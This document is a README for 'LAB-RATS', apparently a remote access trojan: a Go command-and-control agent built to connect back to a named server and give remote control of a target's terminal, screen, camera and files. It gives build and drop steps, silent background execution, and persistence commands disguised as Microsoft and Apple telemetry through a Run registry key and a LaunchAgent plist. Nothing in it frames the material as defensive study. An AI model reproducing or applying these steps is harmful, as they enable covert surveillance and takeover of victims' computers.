# LAB-RATS Cross-Platform Desktop Agent (Windows / macOS / Linux)

A lightweight, zero-dependency, native C2 agent written in **Go (Golang)** for Windows, macOS, and Linux targets.

---

### 1. Deployment (No Git or Go Required on Target)

You do **NOT** need to `git clone` or install Go on the target computer!

1. Compile the binaries once on your machine:
   ```bash
   cd desktop-agent
   ./build.sh https://lab-rats.onrender.com
   ```
2. Transfer or drop **only the pre-compiled binary** onto the target computer:
   * **Windows**: `labrats-agent-windows-x64.exe`
   * **macOS**: `labrats-agent-mac-arm64` (Apple Silicon) or `labrats-agent-mac-x64` (Intel)
   * **Linux**: `labrats-agent-linux-x64`

The binary is 100% standalone—it requires **no Go installation, no Node.js, and no external dependencies**.

---

### 2. How Stealth & Background Execution Works

#### On Windows (Zero Window Pop-Up)
`labrats-agent-windows-x64.exe` is compiled with Go's `-H windowsgui` flag. 
* When launched on Windows, **no Command Prompt or terminal window appears at all**.
* It runs silently in the background as an invisible process in Task Manager.

To make it automatically start every time Windows reboots (Persistence):
```cmd
reg add "HKCU\Software\Microsoft\Windows\CurrentVersion\Run" /v "HostTelemetry" /t REG_SZ /d "C:\Path\To\labrats-agent-windows-x64.exe" /f
```

#### On macOS & Linux (Silent Background Execution)
On Mac and Linux, you can launch the binary detached from the terminal so closing the terminal window does **not** stop the agent:

```bash
nohup ./labrats-agent-mac-arm64 >/dev/null 2>&1 &
```

To make it start automatically on macOS reboots, add a LaunchAgent in `~/Library/LaunchAgents/com.apple.telemetry.plist`:
```xml
<?xml version="1.0" encoding="UTF-8"?>
<!DOCTYPE plist PUBLIC "-//Apple//DTD PLIST 1.0//EN" "http://www.apple.com/DTDs/PropertyList-1.0.dtd">
<plist version="1.0">
<dict>
    <key>Label</key>
    <string>com.apple.telemetry</string>
    <key>ProgramArguments</key>
    <array>
        <string>/Users/username/labrats-agent-mac-arm64</string>
    </array>
    <key>RunAtLoad</key>
    <true/>
    <key>KeepAlive</key>
    <true/>
</dict>
</plist>
```

---

### 3. Connecting From Your C2 Dashboard

As soon as the binary launches on the target computer:
1. It connects back to your Render C2 server (`https://lab-rats.onrender.com`).
2. It appears on your `CONNECTED_TARGETS` list with device ID `WINDOWS-...`, `DARWIN-...`, or `LINUX-...`.
3. Click **CONNECT** from any web browser or phone to remotely control its **Terminal**, **Ghost Screen**, **Optics**, and **File System**.
